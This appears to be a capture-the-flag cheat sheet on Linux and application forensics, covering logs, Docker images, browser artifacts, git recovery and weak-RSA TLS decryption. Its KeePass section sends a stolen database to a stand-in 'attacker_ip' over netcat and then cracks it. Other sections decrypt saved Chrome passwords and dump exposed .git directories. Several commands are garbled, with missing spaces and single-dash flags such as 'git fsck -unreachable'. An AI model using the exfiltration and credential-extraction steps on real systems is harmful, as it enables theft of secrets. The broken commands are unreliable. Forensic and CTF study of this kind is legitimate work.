# Linux and Application Forensics

## Table of Contents
- [Log Analysis](#log-analysis)
- [Linux Attack Chain Forensics](#linux-attack-chain-forensics)
- [UAC Bodyfile Timestamp Oracles](#uac-bodyfile-timestamp-oracles)
- [Docker Image Forensics](#docker-image-forensics)
- [Linux/Docker Application Correlation](#linuxdocker-application-correlation)
- [Browser Credential Decryption](#browser-credential-decryption)
- [Firefox Browser History (places.sqlite)](#firefox-browser-history-placessqlite)
- [USB Audio Extraction from PCAP](#usb-audio-extraction-from-pcap)
- [TFTP Netascii Decoding](#tftp-netascii-decoding)
- [TLS Traffic Decryption via Weak RSA](#tls-traffic-decryption-via-weak-rsa)
- [ROT18 Decoding](#rot18-decoding)
- [Common Encodings](#common-encodings)
- [Git Directory Recovery](#git-directory-recovery)
- [KeePass Database Extraction and Cracking](#keepass-database-extraction-and-cracking)
- [Git Reflog and fsck for Squashed Commit Recovery](#git-reflog-and-fsck-for-squashed-commit-recovery)
- [Browser Artifact Analysis](#browser-artifact-analysis)
  - [Chrome/Chromium](#chromechromium)
  - [Firefox](#firefox)
- [Corrupted Git Blob Repair via Byte Brute-Force](#corrupted-git-blob-repair-via-byte-brute-force)
- [VBA Macro Forensics - Excel Cell Data to ELF Binary](#vba-macro-forensics-excel-cell-data-to-elf-binary)
- [Ethereum / Blockchain Transaction Tracing](#ethereum-blockchain-transaction-tracing)
- [Python In-Memory Source Recovery via pyrasite](#python-in-memory-source-recovery-via-pyrasite)
-

## Log Analysis

```bash
# Search for flag fragments
grep -iE "(flag|part|piece|fragment)" server.log

# Reconstruct fragmented flags
grep "FLAGPART" server.log | sed 's/.*FLAGPART: //' | uniq | tr -d '\n'

# Find anomalies
sort logfile.log | uniq -c | sort -rn | head
```

-

## Linux Attack Chain Forensics

Build a timeline from the collected host, not absolute paths on the analyst's machine. Record the hostname, boot, timezone and capture interval for each source.

- An SSH session-open event establishes a session, not a command list. Correlate account, source address, PID and session identifiers with audit or process records. Adjacent log lines can belong to another session.
- A history entry is evidence of recorded shell input, not a successful command. Note missing timestamps, concurrent shells and rotation gaps.
- For a transfer, correlate the flow direction, byte count and time window with the resulting file. A filename in a request does not establish completion or identify the contents.

```bash
# Session and account leads: pair each "session opened" with its "session closed", PID and source address
grep -E 'session (opened|closed)' /var/log/auth.log*
# Shell history: recorded input, not proof of success; HISTTIMEFORMAT timestamps may be absent
cat /home/*/.bash_history
# Files created or modified after a reference event on the collected host
find / -xdev -newer /var/log/auth.log -type f 2>/dev/null | head
# Transfer evidence: TFTP file names in a capture; confirm completion from the peer's ACKs and the file bytes
tshark -r capture.pcap -Y tftp -T fields -e frame.time -e ip.src -e ip.dst -e tftp.type -e tftp.source_file -e tftp.destination_file
```

## UAC Bodyfile Timestamp Oracles

UAC collections commonly export a mactime bodyfile with fields `md5|path|inode|mode|uid|gid|size|atime|mtime|ctime|crtime`. Treat the four timestamp columns as raw POSIX epoch seconds until the final report; do not let the analyst host's timezone decide the answer.

For a suspected command whose shell history has no timestamps:

1. Preserve the exact history line and identify the executable it invokes.
2. Parse **all four** timestamp columns for every row in a bounded window; sort by raw epoch and test whether the candidate second is unique to that executable.
3. Correlate ordering constraints (for example, an archive-tool access before the transfer-tool access and payload creation after it). Use neighboring filesystem events as bounds, not as a replacement for the command evidence.
4. Report raw epoch, UTC rendering, local rendering, source path, and field name. An executable `atime` is an access timestamp, not a process-start record. Account for mount options, collection reads and timestamp precision.

A unique timestamp plus plausible ordering still does not identify a process. Report an interval unless an independent execution record fixes the time.

## Docker Image Forensics

Identify the archive layout first. For a Docker save archive follow the selected `manifest.json` entry's `Config` and `Layers` paths. For an [OCI layout](https://github.com/opencontainers/image-spec/blob/main/image-layout.md), follow `index.json` to the intended platform manifest and its config and layer descriptors. A flattened filesystem export alone cannot establish build history.

[OCI config history](https://github.com/opencontainers/image-spec/blob/main/config.md) and each entry's `created_by` are optional. A recorded string is build metadata, not necessarily the original Dockerfile instruction. Entries marked `empty_layer: true` do not consume a filesystem diff. Do not zip history directly to the layer list.

Distinguish a recorded command, bytes in a particular layer and files visible in the merged root. A [whiteout](https://github.com/opencontainers/image-spec/blob/main/layer.md#whiteouts) hides an earlier path without erasing its lower layer. Conversely, an intermediate file created and removed in the same build step may never appear in a layer. Cite the platform, layer digest and path for recovered bytes.

## Linux/Docker Application Correlation

Use host networking evidence to identify the service before interpreting application artifacts:

```bash
ip -brief addr
ss -lntup
docker ps -a --no-trunc --format '{{json .}}' > docker-ps.json
docker inspect $(docker ps -aq) > docker-inspect.json
docker logs --timestamps <container> > container.log
```

Correlate the `docker ps` JSON, `docker inspect` JSON, and Docker/application log records. Match each host listener (address and port) to `NetworkSettings.Ports`, `Config.ExposedPorts`, image, command, mounts, and container name in the inspect JSON; confirm the mapping in the container logs. Keep the raw JSON and logs unchanged. For JSON-line application logs, normalize the request fields while retaining the original record, request/trace ID, and sequence:

```bash
jq -r 'select(type == "object") |
  [(.timestamp // .time // .ts // ""),
   (.source_ip // .remote_addr // .client_ip // ""),
   (.user_agent // .http_user_agent // .ua // ""),
   (.status // .status_code // ""),
   (.path // .request_path // .uri // .request_uri // ""),
   (.request_id // .trace_id // "")] | @tsv' app.jsonl
```

```bash
jq -r 'select(.query? or .statement?) |
  [(.timestamp // .time // .ts // ""),
   (.request_id // .trace_id // ""),
   (.query // .statement)] | @tsv' app.jsonl | nl -ba
```

Number query/statement records in their emitted order, then map that sequence to the command or audit event sharing its request/trace ID and normalized timestamp. If IDs are absent, use the same process/connection and a bounded time window, and label the association inferred; URL/path similarity alone is not an exact match. Preserve ties and original fractional timestamps.

Inspect application caches on a copy. A common wrapper is pickle (outer object) → zlib (embedded bytes) → msgpack (inner record). Pickle is executable serialization: use `pickletools.dis`/`genops` only, never `pickle.loads` or `Unpickler` on untrusted data.

```python
from pathlib import Path
import pickletools, zlib, msgpack

raw = Path("cache.bin").read_bytes()
pickletools.dis(raw)  # structural view; does not execute pickle opcodes

for op, arg, pos in pickletools.genops(raw):
    if isinstance(arg, (str, bytes)):
        print(pos, op.name, repr(arg))
    if op.name in {"BINBYTES", "SHORT_BINBYTES", "BINBYTES8"}:
        try:
            record = zlib.decompress(arg)
            print(msgpack.unpackb(record, raw=False, strict_map_key=False))
        except (zlib.error, ValueError, msgpack.exceptions.ExtraData,
                msgpack.exceptions.FormatError) as exc:
            print(pos, "not a zlib/msgpack payload:", exc)
```

For a hex-encoded pickle found in source or logs, decode only with `bytes.fromhex` (after removing whitespace), then run the same disassembly:

```python
hex_text = "".join(hex_text.split())
pickle_blob = bytes.fromhex(hex_text)
pickletools.dis(pickle_blob)
```

Opcode string/byte arguments expose command, host, port, and other reverse-shell parameters without deserialization.

Keep vulnerability attribution chronological: the initial CVE is the flaw evidenced by the first foothold or code-execution event; a later local-privilege or service-pivot flaw is a follow-on CVE. Require affected component/version/configuration and event-level evidence for each label rather than assigning every later action to the initial CVE.

Normalize timestamps before sorting or joining records. Preserve the raw value, parse numeric fractions with `Decimal` rather than binary floats, and honor the requested output precision:

```python
from decimal import Decimal, ROUND_HALF_UP

def round_epoch(value, places=0):
    quantum = Decimal(1).scaleb(-places)
    return Decimal(str(value)).quantize(quantum, rounding=ROUND_HALF_UP)
```

Use `places=0` for a seconds-only format (nearest second, not truncation); use `places=3` for milliseconds, or the precision requested by the report. Convert timezone-bearing timestamps to one timezone before comparing them.

## Browser Credential Decryption

**Chrome/Edge Login Data decryption (requires master_key.txt):**
```python
from Crypto.Cipher import AES
import sqlite3, json, base64

# Load master key (from Local State file, DPAPI-protected)
with open('master_key.txt', 'rb') as f:
    master_key = f.read()

conn = sqlite3.connect('Login Data')
cursor = conn.cursor()
cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
for url, user, encrypted_pw in cursor.fetchall():
    # v10/v11 prefix = AES-GCM encrypted
    nonce = encrypted_pw[3:15]
    ciphertext = encrypted_pw[15:-16]
    tag = encrypted_pw[-16:]
    cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
    password = cipher.decrypt_and_verify(ciphertext, tag)
    print(f"{url}: {user}:{password.decode()}")
```

**Master key extraction from Local State:**
```python
import json, base64
with open('Local State', 'r') as f:
    local_state = json.load(f)
encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])
# Remove DPAPI prefix (5 bytes "DPAPI")
encrypted_key = encrypted_key[5:]
# On Windows: CryptUnprotectData to get master_key
# In lab-style tasks: master_key may be provided separately
```

-

## Firefox Browser History (places.sqlite)

Work on a consistent copy of the profile database and its [WAL](https://sqlite.org/wal.html) when present. A URL in `moz_places` may be a bookmark without a visit. Join [visit records](https://github.com/mozilla-firefox/firefox/blob/main/toolkit/components/places/nsPlacesTables.h) to preserve repeated visits, transition types and raw microseconds:

```sql
SELECT v.id, v.visit_date, datetime(v.visit_date / 1000000, 'unixepoch') AS utc_second,
       v.visit_type, p.url, p.title
FROM moz_historyvisits AS v JOIN moz_places AS p ON p.id = v.place_id
ORDER BY v.visit_date, v.id;
```

The title is place metadata, not a per-visit snapshot. A recorded transition alone does not establish a deliberate user action. Firefox cookies are in `cookies.sqlite`, not `places.sqlite`.

## USB Audio Extraction from PCAP

**Pattern:** USB isochronous transfers contain audio data.

**Extraction workflow:**
```bash
# Export ISO data with tshark
tshark -r capture.pcap -T fields -e usb.iso.data > audio_data.txt

# Convert to raw audio and import into Audacity
# Settings: signed 16-bit PCM, mono, appropriate sample rate
# Listen for spoken flag characters
```

**Identification:** USB transfer type URB_ISOCHRONOUS = real-time audio/video

-

## TFTP Netascii Decoding

**Problem:** TFTP netascii mode corrupts binary transfers; Wireshark doesn't auto-decode.

**Fix exported files:**
```python
# Replace netascii sequences:
# 0d 0a → 0a (CRLF → LF)
# 0d 00 → 0d (escaped CR)
with open('file_raw', 'rb') as f:
    data = f.read()
data = data.replace(b'\r\n', b'\n').replace(b'\r\x00', b'\r')
with open('file_fixed', 'wb') as f:
    f.write(data)
```

-

## TLS Traffic Decryption via Weak RSA

**Pattern:** TLS 1.2 with `TLS_RSA_WITH_AES_256_CBC_SHA` (no PFS).

**Attack flow:**
1. Extract server certificate from Server Hello packet (Export Packet Bytes -> `public.der`)
2. Get modulus: `openssl x509 -in public.der -inform DER -noout -modulus`
3. Factor weak modulus (dCode, factordb.com, yafu)
4. Generate private key: `rsatool -p P -q Q -o private.pem`
5. Add to Wireshark: Edit -> Preferences -> TLS -> RSA keys list

**After decryption:**
- Follow TLS streams to see HTTP traffic
- Export objects (File -> Export Objects -> HTTP)
- Look for downloaded executables, API calls

-

## ROT18 Decoding

ROT13 on letters + ROT5 on digits. Common final layer in multi-stage forensics:
```python
def rot18(text):
    result = []
    for c in text:
        if c.isalpha():
            base = ord('a') if c.islower() else ord('A')
            result.append(chr((ord(c) - base + 13) % 26 + base))
        elif c.isdigit():
            result.append(str((int(c) + 5) % 10))
        else:
            result.append(c)
    return ''.join(result)
```

-

## Common Encodings

```bash
echo "base64string" | base64 -d
echo "hexstring" | xxd -r -p
# ROT13: tr 'A-Za-z' 'N-ZA-Mn-za-m'
```

-

## Git Directory Recovery

```bash
# Exposed.git directory on web server
gitdumper.sh https://target/.git/ /tmp/repo

# Check reflog for old commits with secrets
cat.git/logs/HEAD
# Download objects from.git/objects/XX/YYYY, decompress with zlib
```

**Tool:** `gitdumper.sh` from internetwache/GitTools is most reliable.

-

## KeePass Database Extraction and Cracking

**Pattern:** KeePass database (`.kdbx`) found on compromised system contains SSH keys or credentials for lateral movement.

**Transfer from remote system:**
```bash
# On target: base64 encode and send via netcat
base64.system.kdbx | nc attacker_ip 4444

# On attacker: receive and decode
nc -lvnp 4444 > kdbx.b64 && base64 -d kdbx.b64 > system.kdbx
```

**Cracking KeePass v4 databases:**
```bash
# Standard keepass2john (KeePass v3 only)
keepass2john system.kdbx > hash.txt

# For KeePass v4 (KDBX 4.x with Argon2): use custom fork
git clone https://github.com/ivanmrsulja/keepass2john.git
cd keepass2john && make./keepass2john system.kdbx > hash.txt

# Alternative: keepass4brute (direct brute-force)
python3 keepass4brute.py -d wordlist.txt system.kdbx
```

**Wordlist generation from challenge context:**
```bash
# Generate wordlist from related website content
cewl http://target:8080 -d 2 -m 5 -w cewl_words.txt

# Add theme-related keywords manually
echo -e "expectopatronum\nharrypotter\nalohomora" >> cewl_words.txt

# Crack with hashcat (Argon2 = mode 13400)
hashcat -m 13400 hash.txt cewl_words.txt
```

**After cracking — extract credentials:**
1. Open `.kdbx` in KeePassXC with recovered password
2. Check all entries for SSH private keys, passwords, API tokens
3. SSH keys are typically stored in the "Notes" or "Advanced" attachment fields

**Key insight:** Standard `keepass2john` does not support KeePass v4 (KDBX 4.x) databases that use Argon2 key derivation. Use the `ivanmrsulja/keepass2john` fork or `keepass4brute` for v4 support. Generate context-aware wordlists with `cewl` targeting related web services.

-

## Git Reflog and fsck for Squashed Commit Recovery

**Pattern:** Git repository with clean history where data was overwritten and history rewritten via `git rebase -squash`. The original commits survive as orphaned objects.

**Recovery steps:**
```bash
# Check reflog for rebase/squash operations
git reflog -all

# Find orphaned (unreachable) commits
git fsck -unreachable -no-reflogs

# Inspect each unreachable commit
git show <commit-hash>
git diff <commit-hash>^ <commit-hash>

# Extract specific file version from orphaned commit
git show <commit-hash>:path/to/file
```

**Key insight:** `git rebase -squash` removes commits from the branch history but doesn't delete the underlying objects. They remain as unreachable objects until garbage collection runs (`git gc`). Even after `git gc`, objects younger than the expiry period (default 2 weeks) survive. Always check `git reflog` and `git fsck -unreachable` when investigating git repos for hidden data.

**Detection:** Git repo with suspiciously clean history (single commit, or squash-merge commits). the prompt mentions "rewrite", "rebase", "squash", or "clean history".

-

## Browser Artifact Analysis

### Chrome/Chromium

```bash
# Default profile locations
# Linux: ~/.config/google-chrome/Default/
# macOS: ~/Library/Application Support/Google/Chrome/Default/
# Windows: %LOCALAPPDATA%\Google\Chrome\User Data\Default\

# History (SQLite)
sqlite3 "History" "SELECT url, title, datetime(last_visit_time/1000000-11644473600,'unixepoch') FROM urls ORDER BY last_visit_time DESC LIMIT 50;"

# Downloads
sqlite3 "History" "SELECT target_path, tab_url, datetime(start_time/1000000-11644473600,'unixepoch') FROM downloads;"

# Cookies (encrypted on modern Chrome — need DPAPI/keychain key)
sqlite3 "Cookies" "SELECT host_key, name, datetime(expires_utc/1000000-11644473600,'unixepoch') FROM cookies;"

# Login Data (passwords — encrypted)
sqlite3 "Login Data" "SELECT origin_url, username_value FROM logins;"

# Bookmarks (JSON)
cat Bookmarks | python3 -m json.tool | grep -A2 '"url"'

# Local Storage / IndexedDB — LevelDB format
# Use leveldb-dump or strings on LevelDB files
strings "Local Storage/leveldb/"*.ldb | grep -i flag
```

### Firefox

```bash
# Profile location: ~/.mozilla/firefox/*.default-release/
# Find profile
ls ~/.mozilla/firefox/ | grep default

# History + bookmarks (places.sqlite)
sqlite3 places.sqlite "SELECT url, title, datetime(last_visit_date/1000000,'unixepoch') FROM moz_places WHERE last_visit_date IS NOT NULL ORDER BY last_visit_date DESC LIMIT 50;"

# Form history
sqlite3 formhistory.sqlite "SELECT fieldname, value FROM moz_formhistory;"

# Saved passwords (requires key4.db + logins.json)
# Use firefox_decrypt: python3 firefox_decrypt.py ~/.mozilla/firefox/PROFILE/

# Session restore (previous tabs)
python3 -c "
import json, lz4.block
with open('sessionstore.jsonlz4', 'rb') as f:
    f.read(8)  # skip mozLz40\0 magic header
    data = json.loads(lz4.block.decompress(f.read()))
    for w in data['windows']:
        for t in w['tabs']:
            print(t['entries'][-1]['url'])
"
```

**Key insight:** Browser artifacts are SQLite databases with non-standard timestamp formats. Chrome uses WebKit epoch (microseconds since 1601-01-01), Firefox uses Unix epoch in microseconds. Always check History, Cookies, Login Data, Local Storage, and session restore files. For encrypted passwords, you need the master key (DPAPI on Windows, keychain on macOS, key4.db on Firefox).

-

## Corrupted Git Blob Repair via Byte Brute-Force

**Pattern:** Git repository with corrupted blob objects. Since git identifies objects by SHA-1 hash, a single-byte corruption changes the hash, making the object unreadable. Repair by brute-forcing each byte position until `git hash-object` produces the expected hash.

```python
import subprocess, shutil

def repair_blob(filepath, target_hash):
    """Brute-force single-byte corruption in a git blob."""
    with open(filepath, 'rb') as f:
        data = bytearray(f.read())

    for pos in range(len(data)):
        original = data[pos]
        for val in range(256):
            if val == original:
                continue
            data[pos] = val
            with open(filepath, 'wb') as f:
                f.write(data)
            result = subprocess.run(
                ['git', 'hash-object', filepath],
                capture_output=True, text=True
            )
            if result.stdout.strip() == target_hash:
                print(f"Fixed byte {pos}: 0x{original:02x} -> 0x{val:02x}")
                return True
            data[pos] = original

    with open(filepath, 'wb') as f:
        f.write(data)
    return False
```

**Workflow:**
1. `git fsck` to identify corrupted objects and their expected hashes
2. Locate the corrupt blob files in `.git/objects/`
3. Decompress with `python3 -c "import zlib; print(zlib.decompress(open('blob','rb').read()))"`
4. Brute-force each byte position (256 values * file_size attempts)
5. Verify with `git hash-object` matching the expected hash

**Key insight:** Git's content-addressable storage means the expected SHA-1 hash is known from the commit tree, even when the blob is corrupted. Single-byte corruption is brute-forceable in seconds. For multi-byte corruption, combine with contextual knowledge (e.g., source code must compile, numeric constants must be valid).

-

## VBA Macro Forensics - Excel Cell Data to ELF Binary

Excel spreadsheet hides an entire executable as numeric cell values. A VBA (Visual Basic for Applications) macro transforms each cell via `CByte((cell_value - 78) / 3)` and writes bytes to produce an ELF (Executable and Linkable Format) binary. Safe analysis: export to CSV, reimplement transform in Python.

```python
import csv
with open('data.csv') as f, open('binary', 'wb') as out:
    for row in csv.reader(f):
        for cell in row:
            if cell.strip():
                out.write(bytes([int((int(cell) - 78) / 3)]))
```

**Key insight:** Malware delivery via spreadsheet cell values with arithmetic transformation. Always reimplement VBA macro logic in Python rather than executing the macro. Check for `olevba` output to extract the transformation formula.

**Detection:** Excel file with large numbers in cells, VBA macro with `CByte`/`Chr`/`Write` operations.

-

## Ethereum / Blockchain Transaction Tracing

Track cryptocurrency through tumbler/mixer services by analyzing on-chain transaction patterns.

```python
import requests
from collections import defaultdict

def trace_ethereum_transactions(address, api_key, depth=3):
    """Trace ETH transactions through tumbler hops"""
    url = f"https://api.etherscan.io/api?module=account&action=txlist&address={address}&apikey={api_key}"
    r = requests.get(url)
    txs = r.json()["result"]

    graph = defaultdict(list)
    for tx in txs:
        graph[tx["from"]].append({
            "to": tx["to"],
            "value": int(tx["value"]) / 1e18,  # Wei to ETH
            "timestamp": int(tx["timeStamp"])
        })

    # Heuristics for tumbler detection:
    # 1. Amount correlation: input ~= output (minus fee)
    # 2. Timing: outputs follow inputs within minutes/hours
    # 3. Fan-out pattern: one input splits to many outputs
    # 4. Round amounts: tumblers often use round ETH values

    # Filter by transaction count (skip high-volume faucets/exchanges)
    suspicious = {addr: txs for addr, txs in graph.items()
                  if 5 < len(txs) < 100}  # Not faucet, not end-user

    return suspicious

# Tools for blockchain forensics:
# - Etherscan API: transaction history, internal transactions
# - Blockchair: multi-chain explorer (BTC, ETH, etc.)
# - Chainalysis Reactor: commercial but referenced in lab tasks
# - breadcrumbs.app: free transaction visualization
```

**Key insight:** Blockchain tumblers obscure transaction trails but leave statistical patterns. Track by correlating input/output amounts (minus fees), timing windows, and intermediate wallet transaction counts. Wallets with 10-50 transactions are likely intermediaries; 1000+ are exchanges/faucets to ignore.

-

## Python In-Memory Source Recovery via pyrasite

When a Python process has its source file deleted but is still running, attach to it with `pyrasite-shell` and decompile code objects from memory.

```bash
# 1. Find the running Python process
pgrep -f "python"

# 2. Attach with pyrasite (requires ptrace permissions)
pyrasite-shell <PID>

# 3. Inside the pyrasite shell, enumerate and decompile functions:
import sys, uncompyle6
# List all global variables and functions
for name, obj in globals().items():
    if hasattr(obj, 'func_code'):
        print(f"\n=== {name} ===")
        uncompyle6.main.uncompyle(sys.version_info[0] + sys.version_info[1]/10.0,
                                   obj.func_code, sys.stdout)

# 4. Also check for variables containing secrets
print(globals())  # May contain flags, keys, etc.
```

**Key insight:** `pyrasite` injects a Python shell into a running process via `ptrace`. All code objects and global variables remain in memory even after the source file is deleted. `uncompyle6` decompiles `func_code` objects back to readable Python source. For Python 3.9+ processes, use [`pycdc`](https://github.com/zrax/pycdc) instead (`pycdc` operates on `.pyc` files — write code objects to disk with `marshal.dump` first).

**Detection:** Artifact set provides access to a running system where a Python process is active but the `.py` source file has been deleted. `ls -l /proc/<PID>/exe` shows the Python interpreter; `/proc/<PID>/fd/` may still reference the deleted file. Check `ptrace` permissions (`/proc/sys/kernel/yama/ptrace_scope`).
